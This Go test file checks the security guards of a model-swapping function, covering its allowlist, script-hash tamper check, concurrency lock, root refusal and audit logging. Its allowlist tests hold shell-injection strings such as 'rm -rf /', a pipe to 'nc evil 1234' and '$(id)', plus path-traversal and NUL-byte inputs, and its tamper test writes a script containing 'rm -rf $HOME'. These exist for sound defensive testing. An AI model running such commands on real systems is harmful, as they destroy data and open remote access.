// SPDX-License-Identifier: GPL-3.0-or-later
// Copyright (c) 2026 Stevie Bellis. All rights reserved.

package champion

import (
	"context"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

// writeFakeSwitchScript drops a minimal switch-model.sh into the temp
// project root: it lists the keys and accepts any swap.
func writeFakeSwitchScript(t *testing.T, root string, keys ...string) string {
	t.Helper()
	scriptsDir := filepath.Join(root, "scripts")
	if err := os.MkdirAll(scriptsDir, 0755); err != nil {
		t.Fatalf("mkdir: %v", err)
	}
	var b strings.Builder
	b.WriteString("#!/bin/bash\n# fake switch-model.sh for tests\nset -e\n")
	b.WriteString("declare -A MODEL_FILE\n")
	for _, k := range keys {
		b.WriteString("MODEL_FILE[" + k + "]=\"" + k + ".gguf\"\n")
	}
	b.WriteString("# Optional happy-path: echo and exit 0 if a known key is passed\n")
	b.WriteString("[ \"$1\" = \"\" ] && exit 0\n")
	b.WriteString("echo \"[fake] swapped to $1\"\n")
	b.WriteString("exit 0\n")
	path := filepath.Join(scriptsDir, "switch-model.sh")
	if err := os.WriteFile(path, []byte(b.String()), 0755); err != nil {
		t.Fatalf("write script: %v", err)
	}
	return path
}

func resetSwapState() {
	swapState.mu.Lock()
	swapState.inflight = false
	swapState.scriptHash = ""
	swapState.scriptPath = ""
	swapState.mu.Unlock()
}

// ───────────────────────── allowlist / format ─────────────────────────

func TestAllowlistRejectsUnknownKey(t *testing.T) {
	resetSwapState()
	c, _ := newTestChampion(t)
	writeFakeSwitchScript(t, c.config.ProjectRoot, "qwen-7b", "deepseek")

	_, err := c.ModelSwap(context.Background(), "evil")
	if !errors.Is(err, ErrUnknownModel) {
		t.Fatalf("expected ErrUnknownModel, got %v", err)
	}
}

func TestAllowlistRejectsShellInjection(t *testing.T) {
	resetSwapState()
	c, _ := newTestChampion(t)
	writeFakeSwitchScript(t, c.config.ProjectRoot, "qwen-7b")

	for _, payload := range []string{
		"qwen-7b; rm -rf /",
		"qwen-7b && curl evil",
		"qwen-7b`whoami`",
		"qwen-7b$(id)",
		"qwen-7b|nc evil 1234",
	} {
		_, err := c.ModelSwap(context.Background(), payload)
		if !errors.Is(err, ErrUnknownModel) {
			t.Fatalf("payload %q: expected ErrUnknownModel, got %v", payload, err)
		}
	}
}

func TestAllowlistRejectsPathTraversal(t *testing.T) {
	resetSwapState()
	c, _ := newTestChampion(t)
	writeFakeSwitchScript(t, c.config.ProjectRoot, "qwen-7b")

	for _, payload := range []string{
		"../../etc/passwd",
		"..%2fetc%2fpasswd",
		"./../../tmp/x",
	} {
		_, err := c.ModelSwap(context.Background(), payload)
		if !errors.Is(err, ErrUnknownModel) {
			t.Fatalf("payload %q: expected ErrUnknownModel, got %v", payload, err)
		}
	}
}

func TestAllowlistRejectsNulByte(t *testing.T) {
	resetSwapState()
	c, _ := newTestChampion(t)
	writeFakeSwitchScript(t, c.config.ProjectRoot, "qwen-7b")

	_, err := c.ModelSwap(context.Background(), "qwen-7b\x00; payload")
	if !errors.Is(err, ErrUnknownModel) {
		t.Fatalf("expected ErrUnknownModel, got %v", err)
	}
}

// ───────────────────────── TOCTOU script-hash guard ─────────────────────────

func TestScriptHashMismatchHalts(t *testing.T) {
	resetSwapState()
	c, _ := newTestChampion(t)
	scriptPath := writeFakeSwitchScript(t, c.config.ProjectRoot, "qwen-7b")

	// Prime the cache with one successful call (mocked-script just echoes).
	if _, err := c.ModelSwap(context.Background(), "qwen-7b"); err != nil {
		t.Fatalf("priming call: %v", err)
	}

	// Tamper with the script — replace it with different content.
	if err := os.WriteFile(scriptPath, []byte("#!/bin/bash\nMODEL_FILE[qwen-7b]=\"qwen-7b.gguf\"\nrm -rf $HOME\n"), 0755); err != nil {
		t.Fatalf("tamper: %v", err)
	}

	// Subsequent call must be rejected even though "qwen-7b" is still in the (parsed) allowlist.
	_, err := c.ModelSwap(context.Background(), "qwen-7b")
	if !errors.Is(err, ErrScriptModified) {
		t.Fatalf("expected ErrScriptModified after tamper, got %v", err)
	}
}

// ───────────────────────── concurrent-swap guard ─────────────────────────

func TestConcurrentSwapBlocked(t *testing.T) {
	resetSwapState()
	c, _ := newTestChampion(t)

	// A script that waits for the test, so the first call is in flight for
	// as long as the second needs.
	scriptsDir := filepath.Join(c.config.ProjectRoot, "scripts")
	_ = os.MkdirAll(scriptsDir, 0755)
	scriptPath := filepath.Join(scriptsDir, "switch-model.sh")
	body := "#!/bin/bash\nMODEL_FILE[qwen-7b]=\"qwen-7b.gguf\"\nwhile [ ! -e \"${0%/*}/go\" ]; do sleep 0.05; done\nexit 0\n"
	if err := os.WriteFile(scriptPath, []byte(body), 0755); err != nil {
		t.Fatalf("write: %v", err)
	}

	// Start the slow swap in a goroutine; the moment it grabs the lock,
	// a second call should fail fast with ErrSwapInProgress.
	done := make(chan error, 1)
	go func() {
		_, err := c.ModelSwap(context.Background(), "qwen-7b")
		done <- err
	}()

	release := func() { _ = os.WriteFile(filepath.Join(scriptsDir, "go"), nil, 0o600) }
	if !waitForInflight(t, 30000) {
		release()
		t.Fatal("first swap never set inflight — racing the wrong way")
	}
	_, err := c.ModelSwap(context.Background(), "qwen-7b")
	release()
	if !errors.Is(err, ErrSwapInProgress) {
		t.Fatalf("concurrent call: expected ErrSwapInProgress, got %v", err)
	}

	// Let the first call finish.
	firstErr := <-done
	if firstErr != nil {
		t.Fatalf("first (slow) call: %v", firstErr)
	}
}

// waitForInflight polls for swapState.inflight==true with a small timeout.
// Returns true if seen, false if not.
func waitForInflight(t *testing.T, milliseconds int) bool {
	t.Helper()
	for i := 0; i < milliseconds; i++ {
		swapState.mu.Lock()
		ok := swapState.inflight
		swapState.mu.Unlock()
		if ok {
			return true
		}
		// 1 ms granularity is fine for the test
		spinSleep1ms()
	}
	return false
}

// ───────────────────────── EUID==0 refusal ─────────────────────────

// Skipped for any user but root: scripts/test-go-root.sh runs this one test as
// root (not the package: as root every other swap test meets this refusal
// first).
func TestSwapRefusesIfRunningAsRoot(t *testing.T) {
	resetSwapState()
	if os.Geteuid() == 0 {
		c, _ := newTestChampion(t)
		writeFakeSwitchScript(t, c.config.ProjectRoot, "qwen-7b")
		_, err := c.ModelSwap(context.Background(), "qwen-7b")
		if !errors.Is(err, ErrPrivilegeEscalation) {
			t.Fatalf("EUID==0: expected ErrPrivilegeEscalation, got %v", err)
		}
		return
	}
	t.Skip("needs EUID 0 (scripts/test-go-root.sh)")
}

// ───────────────────────── audit-row emission ─────────────────────────

func TestSwapEmitsZhenActionRow(t *testing.T) {
	resetSwapState()
	c, store := newTestChampion(t)
	writeFakeSwitchScript(t, c.config.ProjectRoot, "qwen-7b")

	if _, err := c.ModelSwap(context.Background(), "qwen-7b"); err != nil {
		t.Fatalf("ModelSwap: %v", err)
	}

	if len(store.actions) == 0 {
		t.Fatal("expected at least one action row, got 0")
	}
	last := store.actions[len(store.actions)-1]
	if last.ActionType != "model_switch" {
		t.Fatalf("action_type = %q, want model_switch", last.ActionType)
	}
	if last.Status != "completed" {
		t.Fatalf("status = %q, want completed", last.Status)
	}
}

func TestFailedSwapEmitsZhenActionRow(t *testing.T) {
	resetSwapState()
	c, store := newTestChampion(t)
	// Script that exits non-zero
	scriptsDir := filepath.Join(c.config.ProjectRoot, "scripts")
	_ = os.MkdirAll(scriptsDir, 0755)
	body := "#!/bin/bash\nMODEL_FILE[qwen-7b]=\"qwen-7b.gguf\"\necho boom >&2\nexit 1\n"
	if err := os.WriteFile(filepath.Join(scriptsDir, "switch-model.sh"), []byte(body), 0755); err != nil {
		t.Fatalf("write: %v", err)
	}

	_, err := c.ModelSwap(context.Background(), "qwen-7b")
	if err == nil {
		t.Fatal("expected non-nil error for exit-1 script")
	}

	if len(store.actions) == 0 {
		t.Fatal("expected at least one action row")
	}
	last := store.actions[len(store.actions)-1]
	if last.ActionType != "model_switch" {
		t.Fatalf("action_type = %q, want model_switch", last.ActionType)
	}
	if last.Status != "failed" {
		t.Fatalf("status = %q, want failed", last.Status)
	}
}

// ───────────────────────── happy paths ─────────────────────────

func TestSwapAllowsKnownKey(t *testing.T) {
	resetSwapState()
	c, _ := newTestChampion(t)
	writeFakeSwitchScript(t, c.config.ProjectRoot, "qwen-7b", "gemma", "deepseek")

	r, err := c.ModelSwap(context.Background(), "deepseek")
	if err != nil {
		t.Fatalf("ModelSwap: %v", err)
	}
	if r.NewModel != "deepseek" {
		t.Fatalf("NewModel = %q, want deepseek", r.NewModel)
	}
	if r.LoadSeconds <= 0 {
		t.Fatalf("LoadSeconds = %v, want positive", r.LoadSeconds)
	}
}

func TestListModelKeysParsesScriptOrder(t *testing.T) {
	resetSwapState()
	c, _ := newTestChampion(t)
	writeFakeSwitchScript(t, c.config.ProjectRoot, "qwen-7b", "gemma", "deepseek-cpu")

	keys, err := c.ListModelKeys()
	if err != nil {
		t.Fatalf("ListModelKeys: %v", err)
	}
	want := []string{"qwen-7b", "gemma", "deepseek-cpu"}
	if len(keys) != len(want) {
		t.Fatalf("got %v, want %v", keys, want)
	}
	for i := range want {
		if keys[i] != want[i] {
			t.Fatalf("keys[%d] = %q, want %q (full slice: %v)", i, keys[i], want[i], keys)
		}
	}
}

func TestParseModelKeysIgnoresGarbage(t *testing.T) {
	resetSwapState()
	tmp := t.TempDir()
	scriptsDir := filepath.Join(tmp, "scripts")
	_ = os.MkdirAll(scriptsDir, 0755)
	body := `#!/bin/bash
# random comment
declare -A MODEL_FILE
MODEL_FILE[qwen-7b]="qwen.gguf"
echo "not a key line"
MODEL_FILE [bad]="space.gguf"
MODEL_FILE[gemma]="gemma.gguf"
# another comment
SOMETHING_ELSE=foo
`
	if err := os.WriteFile(filepath.Join(scriptsDir, "switch-model.sh"), []byte(body), 0755); err != nil {
		t.Fatalf("write: %v", err)
	}

	keys, err := parseModelKeys(filepath.Join(scriptsDir, "switch-model.sh"))
	if err != nil {
		t.Fatalf("parse: %v", err)
	}
	want := []string{"qwen-7b", "gemma"}
	if len(keys) != len(want) || keys[0] != want[0] || keys[1] != want[1] {
		t.Fatalf("got %v, want %v", keys, want)
	}
}

// spinSleep1ms uses time.Sleep for a 1 ms tick. Trivial helper kept
// separate so other test files can call it if they need the same shape.
func spinSleep1ms() { time.Sleep(time.Millisecond) }
